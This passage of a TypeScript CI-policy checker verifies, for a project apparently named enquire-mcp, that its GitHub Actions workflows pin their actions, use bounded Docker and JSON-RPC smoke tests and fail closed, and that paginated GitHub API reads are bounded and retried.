      '  \'{"jsonrpc":"2.0","id":2,"method":"tools/list"}\' \\',
      "  | timeout --kill-after=10s 90s docker run --rm -i enquire-mcp:ci) || docker_status=$?",
      'if [ "$docker_status" -ne 0 ]; then',
      '  echo "::error::Docker MCP smoke exited with status $docker_status"',
      "  printf '%s\\n' \"$out\" | tail -c 1000",
      "  exit 1",
      "fi",
      'grep -q \'"obsidian_search"\' <<<"$out" || { echo "::error::tools/list did not return obsidian_search from the container"; printf \'%s\\n\' "$out" | tail -c 1000; exit 1; }',
      'echo "OK — tools/list returned obsidian_search over stdio"'
    ].join("\n");
    if (
      JSON.stringify(Object.keys(dockerJob).sort()) !== JSON.stringify(["runs-on", "steps", "timeout-minutes"]) ||
      dockerJob["runs-on"] !== "ubuntu-latest" ||
      dockerJob["timeout-minutes"] !== 10 ||
      dockerSteps.length !== 4 ||
      JSON.stringify(Object.keys(dockerCheckoutStep ?? {}).sort()) !== JSON.stringify(["uses", "with"]) ||
      dockerCheckoutStep?.uses !== "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1" ||
      // A11-1a — the docker job's checkout carries the credential hygiene, and
      // the block is pinned exactly like the pinned action above it.
      JSON.stringify(Object.keys(yamlRecord(dockerCheckoutStep?.with) ?? {}).sort()) !==
        JSON.stringify(["persist-credentials"]) ||
      yamlRecord(dockerCheckoutStep?.with)?.["persist-credentials"] !== false ||
      JSON.stringify(Object.keys(dockerBuildStep ?? {}).sort()) !== JSON.stringify(["name", "run"]) ||
      dockerBuildStep?.name !== "Build the introspection image" ||
      dockerBuildStep?.run !== "docker build -t enquire-mcp:ci ." ||
      cliDockerSteps.length !== 1 ||
      mcpDockerSteps.length !== 1 ||
      JSON.stringify(Object.keys(cliDockerStep ?? {}).sort()) !== JSON.stringify(["env", "name", "run", "shell"]) ||
      JSON.stringify(Object.keys(mcpDockerStep ?? {}).sort()) !== JSON.stringify(["env", "name", "run", "shell"]) ||
      cliDockerStep?.shell !== "bash" ||
      mcpDockerStep?.shell !== "bash" ||
      JSON.stringify(cliDockerEnv) !== JSON.stringify({ BASH_ENV: "" }) ||
      JSON.stringify(mcpDockerEnv) !== JSON.stringify({ BASH_ENV: "" }) ||
      mutationMatchCount(workflow, "docker run") !== 2 ||
      cliDockerRun.trimEnd() !== expectedCliDockerRun ||
      mcpDockerRun.trimEnd() !== expectedMcpDockerRun
    ) {
      problems.push("docker smoke probes must be exactly bounded and fail closed on process status");
    }
  }

  if (!smokeJob) return [...problems, "missing smoke job"];
  const smokeNeeds = Array.isArray(smokeJob.needs) ? smokeJob.needs.filter((item) => typeof item === "string") : [];
  if (smokeNeeds.length !== 2 || !smokeNeeds.includes("test") || !smokeNeeds.includes("test-windows")) {
    problems.push("smoke must wait for exactly the Linux matrix and blocking Windows job");
  }
  if (smokeJob.if !== `\${{ always() }}`) {
    problems.push("smoke must run its prerequisite gate even after an upstream failure");
  }
  if ("continue-on-error" in smokeJob) {
    problems.push("smoke job must not declare continue-on-error");
  }
  if (yamlRecord(smokeJob.env)?.NPM_CONFIG_ENGINE_STRICT !== "true") {
    problems.push("smoke job must enforce npm engine-strict");
  }
  const smokeSteps = yamlSteps(smokeJob);
  if (smokeSteps.slice(1).some((step) => "continue-on-error" in step || "if" in step)) {
    problems.push("smoke functional steps must be unconditional and fail-capable");
  }
  const prerequisiteGate = smokeSteps[0];
  const prerequisiteEnv = yamlRecord(prerequisiteGate?.env);
  const prerequisiteRun = runBody(prerequisiteGate);
  if (
    prerequisiteGate?.name !== "Require Linux and Windows test prerequisites" ||
    "continue-on-error" in (prerequisiteGate ?? {}) ||
    "if" in (prerequisiteGate ?? {}) ||
    prerequisiteEnv?.LINUX_TEST_RESULT !== `\${{ needs.test.result }}` ||
    prerequisiteEnv?.WINDOWS_TEST_RESULT !== `\${{ needs['test-windows'].result }}` ||
    !prerequisiteRun.includes('"$LINUX_TEST_RESULT" != "success"') ||
    !prerequisiteRun.includes('"$WINDOWS_TEST_RESULT" != "success"') ||
    !prerequisiteRun.includes("] || [") ||
    !prerequisiteRun.includes("exit 1")
  ) {
    problems.push("smoke prerequisite gate must fail closed on either Linux or Windows failure");
  }
  const smokeSetup = smokeSteps.find(
    (step) => typeof step.uses === "string" && step.uses.startsWith("actions/setup-node@")
  );
  if (yamlRecord(smokeSetup?.with)?.["node-version"] !== floor) {
    problems.push(`smoke must run exact engines.node floor ${floor}`);
  }
  const smokeInstall = namedStep(smokeSteps, "Install deps (npm ci with retry)");
  if (smokeInstall?.run !== NPM_CI_HELPER_COMMAND) {
    problems.push("smoke job missing bounded npm ci helper");
  }
  if (!smokeSteps.some((step) => step.run === "npm run build")) {
    problems.push("smoke job missing npm run build");
  }
  const scanRun = runBody(namedStep(smokeSteps, "JSON-RPC smoke test (scan path)"));
  if (!scanRun.includes("node scripts/smoke.mjs") || scanRun.includes("--with-fts")) {
    problems.push("smoke job missing the scan-path command");
  }
  const ftsRun = runBody(namedStep(smokeSteps, "JSON-RPC smoke test (FTS5 --persistent-index path)"));
  if (!ftsRun.includes("node scripts/smoke.mjs") || !ftsRun.includes("--with-fts")) {
    problems.push("smoke job missing the persistent-FTS command");
  }

  return problems;
}

function remoteGateScriptProblems(packageConsumer: string, protocolConformance: string): string[] {
  const problems: string[] = [];
  if (
    !packageConsumer.includes("function npmProcessSpec(") ||
    !packageConsumer.includes("npm-cli.js") ||
    !packageConsumer.includes("refusing to invoke a .cmd shim") ||
    packageConsumer.includes('const NPM = process.platform === "win32" ? "npm.cmd"')
  ) {
    problems.push("package-consumer must execute npm through a cross-platform JavaScript entrypoint");
  }
  if (
    !packageConsumer.includes("export function packageCliProcessSpec(") ||
    !packageConsumer.includes('const binDirectory = path.join(consumerDir, "node_modules", ".bin")') ||
    !packageConsumer.includes('args: ["/d", "/s", "/c", "enquire-mcp.cmd --version"]') ||
    !packageConsumer.includes('const shim = path.join(binDirectory, "enquire-mcp")') ||
    !packageConsumer.includes("verifyPackagedCli(consumerDir, packageRoot, rootPackage.version, mode)") ||
    packageConsumer.includes('spawnSync(process.execPath, [path.join(packageRoot, "dist", "index.js")')
  ) {
    problems.push("package-consumer must exercise the installed npm bin shim on every platform");
  }
  if (
    !packageConsumer.includes('runNpm(["install", "--no-audit"') ||
    packageConsumer.includes('runNpm(["install", "--ignore-scripts"')
  ) {
    problems.push("package-consumer normal installs must execute lifecycle and optional dependency paths");
  }
  if (mutationMatchCount(packageConsumer, "Object.keys(rootPackage.optionalDependencies ?? {})") !== 1) {
    problems.push("package-consumer omit lane must derive the complete optional dependency inventory");
  }
  if (
    !packageConsumer.includes("export const OPTIONAL_DEPENDENCY_PROBES = Object.freeze([") ||
    !packageConsumer.includes(
      '{ packageName: "pdfjs-dist", specifier: "pdfjs-dist/legacy/build/pdf.mjs", exportPaths: [["getDocument"]] }'
    ) ||
    !packageConsumer.includes("function writeOptionalLoadabilityProbe(consumerDir, optionalProbes)") ||
    mutationMatchCount(packageConsumer, "allowedMissingPlatforms") !== 2 ||
    !packageConsumer.includes('allowedMissingPlatforms: Object.freeze(["win32"])') ||
    !packageConsumer.includes("export function optionalDependencyMayBeMissing(probe, platform = process.platform)") ||
    !packageConsumer.includes("return probe.allowedMissingPlatforms?.includes(platform) === true;") ||
    !packageConsumer.includes("optionalDependencyMayBeMissing(optionalProbe, process.platform)") ||
    !packageConsumer.includes("const loadableOptionalProbes = []") ||
    !packageConsumer.includes("optional dependency probe inventory differs from package.json") ||
    !packageConsumer.includes("const resolved = import.meta.resolve(importSpecifier)") ||
    !packageConsumer.includes('const expectedPackageRoot = path.join(nodeModulesRoot, ...packageName.split("/"))') ||
    !packageConsumer.includes("const loaded = await import(importSpecifier)") ||
    !packageConsumer.includes('assert.equal(typeof capability, "function"') ||
    !packageConsumer.includes('database.prepare("SELECT 1 AS ok").get().ok') ||
    !packageConsumer.includes("writeOptionalLoadabilityProbe(consumerDir, loadableOptionalProbes)") ||
    !packageConsumer.includes(
      'run(process.execPath, [path.join(consumerDir, "optional-loadability.mjs")], { cwd: consumerDir })'
    )
  ) {
    problems.push("package-consumer full lane must resolve and load every declared optional dependency");
  }
  if (
    !packageConsumer.includes("if (rejection === undefined)") ||
    !packageConsumer.includes('assert.fail(blockedPath + " privacy negative control unexpectedly succeeded")')
  ) {
    problems.push("package-consumer privacy negative must not catch its own leak assertion");
  }
  if (
    !protocolConformance.includes("failed through an unexpected transport/server error") ||
    !protocolConformance.includes("server was not live after traversal refusal")
  ) {
    problems.push("protocol-conformance traversal negative must distinguish refusal from crash and prove liveness");
  }
  if (
    !protocolConformance.includes('child.kill("SIGKILL")') ||
    !protocolConformance.includes("await waitForChildExit(child, 5_000)")
  ) {
    problems.push("protocol-conformance cleanup must await hard-killed children before deleting fixtures");
  }
  if (
    !protocolConformance.includes('inventory.resources.includes("obsidian://note/01_Projects/Hermes.md")') ||
    !protocolConformance.includes("synthetic note resource is missing; observed=")
  ) {
    problems.push("protocol-conformance must pin slash-preserving note resource URIs on every host");
  }
  return problems;
}

const WRITE_AWARE_PAGINATION_PROBLEM =
  "retrying paginated GitHub reads must keep strict decoding inside one bounded non-authorizing attempt";
const PAGINATION_LOOP_FORBIDDEN_TOKENS = [
  " unique_by",
  " add // []",
  " release create ",
  " release upload ",
  " --method POST",
  " --method PATCH",
  " --method PUT",
  " --method DELETE",
  " --request POST",
  " --request PATCH",
  " --request PUT",
  " --request DELETE"
] as const;
const SHELL_BREAK_TOKEN = /(?:^|[\s;&|(){}<>])break(?=$|[\s;&|(){}<>])/u;
const SHELL_EXIT_ZERO_TOKEN = /(?:^|[\s;&|(){}<>])exit 0(?=$|[\s;&|(){}<>])/u;

interface RetryBoundPaginationSpec {
  loop: string;
  readPrefix?: string;
  read: string;
  readFailure: string;
  readWait: string;
  reset?: string;
  decode: string;
  decodeWait: string;
  terminal: string;
  failure: string;
  consume: string;
}

function compactShellSource(source: string): string {
  return source
    .split(/\\\r?\n\s*/u)
    .join(" ")
    .split(/\s+/u)
    .join(" ");
}

function retryBoundPaginationPairProblems(source: string, spec: RetryBoundPaginationSpec): string[] {
  const compact = compactShellSource(source);
  const loopIndex = compact.indexOf(spec.loop);
  const readPrefix = spec.readPrefix ?? spec.loop;
  const readPrefixIndex = compact.indexOf(readPrefix, loopIndex);
  const readIndex = compact.indexOf(spec.read, loopIndex);
  const firstReadContinueIndex = compact.indexOf("continue", readIndex);
  const readTerminalIndex = compact.indexOf(spec.terminal, readIndex);
  const readFailureIndex = compact.indexOf(spec.readFailure, readTerminalIndex);
  const readExitIndex = compact.indexOf(" exit 1 ", readFailureIndex);
  const readTerminalCloseIndex = compact.indexOf(" fi ", readExitIndex);
  const readResetIndex =
    spec.reset === undefined ? readTerminalCloseIndex : compact.indexOf(spec.reset, readTerminalCloseIndex);
  const readWaitIndex = compact.indexOf(spec.readWait, readResetIndex);
  const readContinueIndex = compact.indexOf("continue", readWaitIndex);
  const readCloseIndex = compact.indexOf(" fi ", readContinueIndex);
  const decodeIndex = compact.indexOf(spec.decode, readCloseIndex);
  const firstDecodeContinueIndex = compact.indexOf("continue", decodeIndex);
  const terminalIndex = compact.indexOf(spec.terminal, decodeIndex);
  const failureIndex = compact.indexOf(spec.failure, terminalIndex);
  const exitIndex = compact.indexOf(" exit 1 ", failureIndex);
  const terminalCloseIndex = compact.indexOf(" fi ", exitIndex);
  const resetIndex = spec.reset === undefined ? terminalCloseIndex : compact.indexOf(spec.reset, terminalCloseIndex);
  const waitIndex = compact.indexOf(spec.decodeWait, resetIndex);
  const continueIndex = compact.indexOf("continue", waitIndex);
  const decoderCloseIndex = compact.indexOf(" fi ", continueIndex);
  const consumeIndex = compact.indexOf(spec.consume, decodeIndex);
  const loopExitIndex = compact.indexOf(" done", loopIndex);
  const loopSlice = compact.slice(loopIndex, loopExitIndex);
  if (
    loopIndex < 0 ||
    readPrefixIndex < loopIndex ||
    readIndex <= readPrefixIndex ||
    readTerminalIndex <= readIndex ||
    readFailureIndex <= readTerminalIndex ||
    readExitIndex <= readFailureIndex ||
    readTerminalCloseIndex <= readExitIndex ||
    readResetIndex < readTerminalCloseIndex ||
    readWaitIndex <= readResetIndex ||
    readContinueIndex <= readWaitIndex ||
    firstReadContinueIndex !== readContinueIndex ||
    readCloseIndex <= readContinueIndex ||
    decodeIndex <= readCloseIndex ||
    terminalIndex <= decodeIndex ||
    failureIndex <= terminalIndex ||
    exitIndex <= failureIndex ||
    terminalCloseIndex <= exitIndex ||
    resetIndex < terminalCloseIndex ||
    waitIndex <= resetIndex ||
    continueIndex <= waitIndex ||
    firstDecodeContinueIndex !== continueIndex ||
    decoderCloseIndex <= continueIndex ||
    consumeIndex <= decoderCloseIndex ||
    loopExitIndex <= consumeIndex ||
    SHELL_BREAK_TOKEN.test(compact.slice(readPrefixIndex + readPrefix.length, readIndex)) ||
    compact.slice(readPrefixIndex + readPrefix.length, readIndex).includes("continue") ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(readPrefixIndex + readPrefix.length, readIndex)) ||
    compact.slice(readIndex + spec.read.length, readTerminalIndex).includes(" fi ") ||
    SHELL_BREAK_TOKEN.test(compact.slice(readIndex, readCloseIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(readIndex, readCloseIndex)) ||
    compact.slice(readTerminalCloseIndex + 4, readContinueIndex).includes(" fi ") ||
    compact.slice(readCloseIndex + 4, decodeIndex).trim().length !== 0 ||
    compact.slice(decodeIndex + spec.decode.length, terminalIndex).includes(" fi ") ||
    compact.slice(terminalCloseIndex + 4, continueIndex).includes(" fi ") ||
    SHELL_BREAK_TOKEN.test(compact.slice(decodeIndex, decoderCloseIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(decodeIndex, decoderCloseIndex)) ||
    compact.slice(decoderCloseIndex + 4, consumeIndex).trim().length !== 0 ||
    PAGINATION_LOOP_FORBIDDEN_TOKENS.some((forbidden) => loopSlice.includes(forbidden))
  ) {
    return [WRITE_AWARE_PAGINATION_PROBLEM];
  }
  return [];
}

interface PaginationFixedPointSpec {
  init: string;
  loop: string;
  observation: string;
  projection: string;
  compare: string;
  assignment: string;
  terminal: string;
  failure: string;
  wait: string;
  consume: string;
  reset: string;
  exactLoopResets: number;
}

function paginationFixedPointProblems(source: string, spec: PaginationFixedPointSpec): string[] {
  const compact = compactShellSource(source);
  const initIndex = compact.indexOf(spec.init);
  const loopIndex = compact.indexOf(spec.loop, initIndex);
  const observationIndex = compact.indexOf(spec.observation, loopIndex);
  const projectionIndex = compact.indexOf(spec.projection, observationIndex);
  const earlyConsumeIndex = compact.indexOf(spec.consume, loopIndex);
  const compareIndex = compact.indexOf(spec.compare, projectionIndex);
  const assignmentIndex = compact.indexOf(spec.assignment, compareIndex);
  const terminalIndex = compact.indexOf(spec.terminal, assignmentIndex);
  const failureIndex = compact.indexOf(spec.failure, terminalIndex);
  const exitIndex = compact.indexOf(" exit 1 ", failureIndex);
  const terminalCloseIndex = compact.indexOf(" fi ", exitIndex);
  const waitIndex = compact.indexOf(spec.wait, terminalCloseIndex);
  const continueIndex = compact.indexOf("continue", waitIndex);
  const firstBranchContinueIndex = compact.indexOf("continue", compareIndex);
  const branchCloseIndex = compact.indexOf(" fi ", continueIndex);
  const consumeIndex = compact.indexOf(spec.consume, branchCloseIndex);
  const loopExitIndex = compact.indexOf(" done", loopIndex);
  const loopSlice = compact.slice(loopIndex, loopExitIndex);
  const resetCount = loopSlice.split(spec.reset).length - 1;
  if (
    initIndex < 0 ||
    loopIndex <= initIndex ||
    observationIndex <= loopIndex ||
    projectionIndex <= observationIndex ||
    compareIndex <= projectionIndex ||
    assignmentIndex <= compareIndex ||
    terminalIndex <= assignmentIndex ||
    failureIndex <= terminalIndex ||
    exitIndex <= failureIndex ||
    terminalCloseIndex <= exitIndex ||
    waitIndex <= terminalCloseIndex ||
    continueIndex <= waitIndex ||
    firstBranchContinueIndex !== continueIndex ||
    branchCloseIndex <= continueIndex ||
    consumeIndex <= branchCloseIndex ||
    loopExitIndex <= consumeIndex ||
    resetCount !== spec.exactLoopResets ||
    compact.slice(observationIndex + spec.observation.length, projectionIndex).includes("continue") ||
    SHELL_BREAK_TOKEN.test(compact.slice(observationIndex + spec.observation.length, projectionIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(observationIndex + spec.observation.length, projectionIndex)) ||
    (earlyConsumeIndex >= 0 && earlyConsumeIndex < branchCloseIndex) ||
    compact.slice(projectionIndex + spec.projection.length, compareIndex).trim().length !== 0 ||
    compact.slice(compareIndex + spec.compare.length, terminalIndex).includes(" fi ") ||
    compact.slice(terminalCloseIndex + 4, continueIndex).includes(" fi ") ||
    SHELL_BREAK_TOKEN.test(compact.slice(loopIndex, branchCloseIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(loopIndex, branchCloseIndex)) ||
    compact.slice(branchCloseIndex + 4, consumeIndex).includes("continue") ||
    SHELL_BREAK_TOKEN.test(compact.slice(branchCloseIndex + 4, consumeIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(branchCloseIndex + 4, consumeIndex)) ||
    PAGINATION_LOOP_FORBIDDEN_TOKENS.some((forbidden) => loopSlice.includes(forbidden))
  ) {
    return [WRITE_AWARE_PAGINATION_PROBLEM];
  }
  return [];
}

interface CompoundPaginationPairSpec {
  read: string;
  decode: string;
  terminal: string;
  failure: string;
  reset: string;
  wait: string;
  consume: string;
}

function compoundPaginationPairProblems(source: string, spec: CompoundPaginationPairSpec): string[] {
  const compact = compactShellSource(source);
  const readIndex = compact.indexOf(spec.read);
  const decodeIndex = compact.indexOf(spec.decode, readIndex);
  const terminalIndex = compact.indexOf(spec.terminal, decodeIndex);
  const failureIndex = compact.indexOf(spec.failure, terminalIndex);
  const exitIndex = compact.indexOf(" exit 1 ", failureIndex);
  const terminalCloseIndex = compact.indexOf(" fi ", exitIndex);
  const resetIndex = compact.indexOf(spec.reset, terminalCloseIndex);
  const waitIndex = compact.indexOf(spec.wait, resetIndex);
  const continueIndex = compact.indexOf("continue", waitIndex);
  const firstContinueIndex = compact.indexOf("continue", decodeIndex);
  const branchCloseIndex = compact.indexOf(" fi ", continueIndex);
  const consumeIndex = compact.indexOf(spec.consume, branchCloseIndex);
  if (
    readIndex < 0 ||
    decodeIndex <= readIndex ||
    compact.slice(readIndex + spec.read.length, decodeIndex).trim() !== "||" ||
    terminalIndex <= decodeIndex ||
    compact.slice(decodeIndex + spec.decode.length, terminalIndex).includes(" fi ") ||
    failureIndex <= terminalIndex ||
    exitIndex <= failureIndex ||
    terminalCloseIndex <= exitIndex ||
    resetIndex <= terminalCloseIndex ||
    waitIndex <= resetIndex ||
    continueIndex <= waitIndex ||
    firstContinueIndex !== continueIndex ||
    branchCloseIndex <= continueIndex ||
    consumeIndex <= branchCloseIndex ||
    SHELL_BREAK_TOKEN.test(compact.slice(decodeIndex, branchCloseIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(decodeIndex, branchCloseIndex)) ||
    compact.slice(branchCloseIndex + 4, consumeIndex).trim().length !== 0
  ) {
    return [WRITE_AWARE_PAGINATION_PROBLEM];
  }
  return [];
}

interface ReleaseTagAmbiguitySpec {
  loop: string;
  count: string;
  guard: string;
  failure: string;
  projection: string;
}

function releaseTagAmbiguityProblems(source: string, spec: ReleaseTagAmbiguitySpec): string[] {
  const compact = compactShellSource(source);
  const loopIndex = compact.indexOf(spec.loop);
  const countIndex = compact.indexOf(spec.count, loopIndex);
  const guardIndex = compact.indexOf(spec.guard, countIndex);
  const failureIndex = compact.indexOf(spec.failure, guardIndex);
  const exitIndex = compact.indexOf(" exit 1 ", failureIndex);
  const firstExitIndex = compact.indexOf(" exit ", guardIndex);
  const guardCloseIndex = compact.indexOf(" fi ", exitIndex);
  const projectionIndex = compact.indexOf(spec.projection, guardCloseIndex);
  if (
    loopIndex < 0 ||
    countIndex <= loopIndex ||
    guardIndex <= countIndex ||
    compact.slice(countIndex + spec.count.length, guardIndex).trim().length !== 0 ||
    failureIndex <= guardIndex ||
    compact.slice(guardIndex + spec.guard.length, failureIndex).includes(" fi ") ||
    exitIndex <= failureIndex ||
    firstExitIndex !== exitIndex ||
    compact.slice(failureIndex + spec.failure.length, exitIndex).includes(" fi ") ||
    guardCloseIndex <= exitIndex ||
    projectionIndex <= guardCloseIndex ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(guardIndex, guardCloseIndex)) ||
    compact.slice(guardIndex, guardCloseIndex).includes("continue") ||
    SHELL_BREAK_TOKEN.test(compact.slice(guardIndex, guardCloseIndex)) ||
    compact.slice(guardCloseIndex + 4, projectionIndex).includes("continue") ||
    SHELL_BREAK_TOKEN.test(compact.slice(guardCloseIndex + 4, projectionIndex)) ||
    SHELL_EXIT_ZERO_TOKEN.test(compact.slice(guardCloseIndex + 4, projectionIndex))
  ) {
    return [WRITE_AWARE_PAGINATION_PROBLEM];
  }
  return [];
}

function releasePaginationRetryProblems(
  gate: string,
  preflight: string,
  prepare: string,
  transaction: string
): string[] {
  const specs: Array<[string, RetryBoundPaginationSpec]> = [
    [
      gate,
      {
        loop: "for (( attempt=1; attempt<=120; attempt++ )); do",
        read: "if ! CI_RUN_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "Exact ci.yml workflow run remained unreadable after 60 minutes",
        readWait: 'ci_wait "CI workflow-run lookup failed',
        decode:
          "if ! CI_RUNS=$(printf '%s' \"$CI_RUN_PAGES\" | node scripts/check-release-integrity.mjs flatten-field workflow_runs); then",
        decodeWait: 'ci_wait "CI workflow-run strict decode failed',
        terminal: 'if [ "$attempt" -eq 120 ]; then',
        failure: "Exact ci.yml workflow-run pages remained unstable after 60 minutes",
        consume: "CI_RUN_COUNT=$(printf"
      }
    ],
    [
      gate,
      {
        loop: "for (( attempt=1; attempt<=120; attempt++ )); do",
        readPrefix:
          "WORKFLOW_RUN_ID=$(printf '%s' \"$WORKFLOW_RUN\" | jq -er '.id | select(type == \"number\" and . > 0 and floor == . and . <= 9007199254740991)')",
        read: "if ! JOB_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "Exact CI workflow-run attempt jobs remained unreadable after 60 minutes",
        readWait: 'ci_wait "CI workflow-run attempt job lookup failed',
        decode:
          "if ! JOBS=$(printf '%s' \"$JOB_PAGES\" | node scripts/check-release-integrity.mjs flatten-field jobs); then",
        decodeWait: 'ci_wait "CI job strict decode failed',
        terminal: 'if [ "$attempt" -eq 120 ]; then',
        failure: "Exact CI workflow-run job pages remained unstable after 60 minutes",
        consume: 'JSON=$(printf \'%s\\n\' "$JOBS" | jq -s --argjson workflow_run "$WORKFLOW_RUN"'
      }
    ],
    [
      preflight,
      {
        loop: "for (( release_preflight_attempt=1; release_preflight_attempt<=12; release_preflight_attempt++ )); do",
        read: "if ! RELEASE_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "GitHub release preflight remained unreadable after 12 bounded checks",
        readWait: "sleep 5",
        decode:
          "if ! RELEASES=$(printf '%s' \"$RELEASE_PAGES\" | node scripts/check-release-integrity.mjs flatten-pages release); then",
        decodeWait: "sleep 5",
        terminal: 'if [ "$release_preflight_attempt" -eq 12 ]; then',
        failure: "GitHub release preflight pages remained unstable after 12 bounded checks",
        consume: "RELEASE_COUNT=$(printf"
      }
    ],
    [
      prepare,
      {
        loop: "for (( create_recovery_attempt=1; create_recovery_attempt<=12; create_recovery_attempt++ )); do",
        read: "if ! RECOVERY_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "Draft create readback remained unreadable after 12 bounded checks",
        readWait: "sleep 5",
        reset: 'RECOVERY_PREVIOUS_INVENTORY=""',
        decode:
          "if ! RECOVERY_RELEASES=$(printf '%s' \"$RECOVERY_PAGES\" | node scripts/check-release-integrity.mjs flatten-pages release); then",
        decodeWait: "sleep 5",
        terminal: 'if [ "$create_recovery_attempt" -eq 12 ]; then',
        failure: "Draft create readback pages remained unstable after 12 bounded checks",
        consume: "RECOVERY_COUNT=$(printf"
      }
    ],
    [
      transaction,
      {
        loop: "for (( release_attempt=1; release_attempt<=12; release_attempt++ )); do",
        read: "if ! RELEASE_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "remained unreadable after 12 bounded checks",
        readWait: "sleep 5",
        reset: 'RELEASE_PREVIOUS_INVENTORY=""',
        decode:
          'if ! RELEASES=$(printf \'%s\' "$RELEASE_PAGES" | node "$RELEASE_EVALUATOR" flatten-pages release); then',
        decodeWait: "sleep 5",
        terminal: 'if [ "$release_attempt" -eq 12 ]; then',
        failure: "pages remained unstable after 12 bounded checks",
        consume: "RELEASE_COUNT=$(printf"
      }
    ],
    [
      transaction,
      {
        loop: "for (( published_list_attempt=1; published_list_attempt<=12; published_list_attempt++ )); do",
        read: "if ! RELEASE_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "Published release list remained unreadable after 12 bounded checks",
        readWait: "sleep 5",
        reset: 'PUBLISHED_PREVIOUS_INVENTORY=""',
        decode:
          'if ! RELEASES=$(printf \'%s\' "$RELEASE_PAGES" | node "$RELEASE_EVALUATOR" flatten-pages release); then',
        decodeWait: "sleep 5",
        terminal: 'if [ "$published_list_attempt" -eq 12 ]; then',
        failure: "Published release pages remained unstable after 12 bounded checks",
        consume: "RELEASE_COUNT=$(printf"
      }
    ],
    [
      transaction,
      {
        loop: "for (( post_publish_asset_attempt=1; post_publish_asset_attempt<=12; post_publish_asset_attempt++ )); do",
        read: "if ! POST_ASSET_PAGES=$(gh_read api --paginate --slurp",
        readFailure: "Published asset collection remained unreadable after 12 bounded checks",
        readWait: "sleep 5",
        reset: 'POST_ASSET_PREVIOUS_INVENTORY=""',
        decode:
          'if ! POST_ASSETS=$(printf \'%s\' "$POST_ASSET_PAGES" | node "$RELEASE_EVALUATOR" flatten-pages asset); then',
        decodeWait: "sleep 5",
        terminal: 'if [ "$post_publish_asset_attempt" -eq 12 ]; then',
        failure: "Published asset pages remained unstable after 12 bounded checks",
        consume: "POST_ASSET_COUNT=$(printf"
      }
    ]
  ];
  const fixedPointSpecs: Array<[string, PaginationFixedPointSpec]> = [
    [
      prepare,
      {
        init: 'RECOVERY_PREVIOUS_INVENTORY=""',
        loop: "for (( create_recovery_attempt=1; create_recovery_attempt<=12; create_recovery_attempt++ )); do",
        observation:
          "RECOVERY_COUNT=$(printf '%s' \"$RECOVERY_RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        projection:
          "RECOVERY_INVENTORY=$(printf '%s' \"$RECOVERY_RELEASES\" | jq -c '[.[] | [.id, .tag_name, .draft, .prerelease]]')",
        compare: 'if [ "$RECOVERY_INVENTORY" != "$RECOVERY_PREVIOUS_INVENTORY" ]; then',
        assignment: 'RECOVERY_PREVIOUS_INVENTORY="$RECOVERY_INVENTORY"',
        terminal: 'if [ "$create_recovery_attempt" -eq 12 ]; then',
        failure: "Draft create readback did not reach a stable inventory after 12 bounded checks",
        wait: "sleep 5",
        consume: "RECOVERY_RELEASE=$(printf",
        reset: 'RECOVERY_PREVIOUS_INVENTORY=""',
        exactLoopResets: 5
      }
    ],
    [
      transaction,
      {
        init: 'RELEASE_PREVIOUS_INVENTORY=""',
        loop: "for (( release_attempt=1; release_attempt<=12; release_attempt++ )); do",
        observation:
          "RELEASE_COUNT=$(printf '%s' \"$RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        projection:
          "RELEASE_INVENTORY=$(printf '%s' \"$RELEASES\" | jq -c '[.[] | [.id, .tag_name, .draft, .prerelease]]')",
        compare: 'if [ "$RELEASE_INVENTORY" != "$RELEASE_PREVIOUS_INVENTORY" ]; then',
        assignment: 'RELEASE_PREVIOUS_INVENTORY="$RELEASE_INVENTORY"',
        terminal: 'if [ "$release_attempt" -eq 12 ]; then',
        failure: "did not reach a stable inventory after 12 bounded checks",
        wait: "sleep 5",
        consume: 'if [ "$RELEASE_COUNT" -eq 1 ]; then break; fi',
        reset: 'RELEASE_PREVIOUS_INVENTORY=""',
        exactLoopResets: 3
      }
    ],
    [
      transaction,
      {
        init: 'PUBLISHED_PREVIOUS_INVENTORY=""',
        loop: "for (( published_list_attempt=1; published_list_attempt<=12; published_list_attempt++ )); do",
        observation:
          "RELEASE_COUNT=$(printf '%s' \"$RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        projection:
          "PUBLISHED_INVENTORY=$(printf '%s' \"$RELEASES\" | jq -c '[.[] | [.id, .tag_name, .draft, .prerelease]]')",
        compare: 'if [ "$PUBLISHED_INVENTORY" != "$PUBLISHED_PREVIOUS_INVENTORY" ]; then',
        assignment: 'PUBLISHED_PREVIOUS_INVENTORY="$PUBLISHED_INVENTORY"',
        terminal: 'if [ "$published_list_attempt" -eq 12 ]; then',
        failure: "Published release list did not reach a stable inventory after 12 bounded checks",
        wait: "sleep 5",
        consume: "RELEASE_JSON=$(printf",
        reset: 'PUBLISHED_PREVIOUS_INVENTORY=""',
        exactLoopResets: 3
      }
    ],
    [
      transaction,
      {
        init: 'POST_ASSET_PREVIOUS_INVENTORY=""',
        loop: "for (( post_publish_asset_attempt=1; post_publish_asset_attempt<=12; post_publish_asset_attempt++ )); do",
        observation: "POST_ASSET_COUNT=$(printf '%s' \"$POST_ASSETS\" | jq 'length')",
        projection:
          "POST_ASSET_INVENTORY=$(printf '%s' \"$POST_ASSETS\" | jq -c '[.[] | [.id, .name, .state, .content_type, .size, .digest]]')",
        compare:
          'if [ "$POST_ASSET_COUNT" -ge 8 ] && [ "$POST_ASSET_INVENTORY" != "$POST_ASSET_PREVIOUS_INVENTORY" ]; then',
